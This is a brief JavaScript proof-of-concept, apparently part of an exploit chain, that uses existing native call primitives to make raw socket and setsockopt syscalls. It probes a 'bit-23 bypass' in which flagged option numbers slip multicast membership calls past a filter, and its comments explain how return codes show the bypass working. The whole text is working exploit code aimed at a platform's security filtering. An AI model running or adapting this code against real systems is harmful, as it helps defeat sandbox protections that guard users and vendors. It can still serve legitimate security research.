// IPv4 membership via the bit-23 bypass: IP_ADD_MEMBERSHIP (0/12), mreq 8 bytes.
// A real join returns 0 and a duplicate returns EADDRINUSE; normal is swallowed.
function poc_run() {
  const t = native_context.targets;
  const mr = malloc(8);
  write32(mr, 0x010000e0);  // 224.0.0.1 (network order)
  write32(mr + 4, 0);       // imr_interface = INADDR_ANY
  return [
    { rax: 0x61, address: t.syscall_wrapper, args: [2, 2, 0], tag: 'sock4' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 0, 12, mr, 8], tag: 'add_normal' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 0, 0x80000c, mr, 8], tag: 'add_bypass' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 0, 0x80000c, mr, 8], tag: 'add_dup' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 0, 0x80000d, mr, 8], tag: 'drop_bypass' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 0, 13, mr, 8], tag: 'drop_normal' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
